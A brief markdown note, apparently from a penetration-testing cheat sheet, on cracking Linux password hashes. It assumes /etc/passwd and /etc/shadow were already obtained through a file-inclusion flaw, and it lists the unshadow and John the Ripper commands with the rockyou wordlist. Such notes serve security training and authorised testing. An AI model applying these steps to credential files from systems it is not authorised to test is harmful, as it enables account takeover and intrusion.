##Assumption
* Don't have root/SYSTEM privilege yet.
* Already have hash of password via LFI or RFI

## Cracking password hash
* Have the content of /etc/passwd and /etc/shadow in password.txt and shadow.txt
* Should be MD5
* unshadow 141-password.txt 141-shadow.txt > 141-unshadow.txt
* john --rules --wordlist=/usr/share/wordlists/rockyou.txt 141-unshadow.txt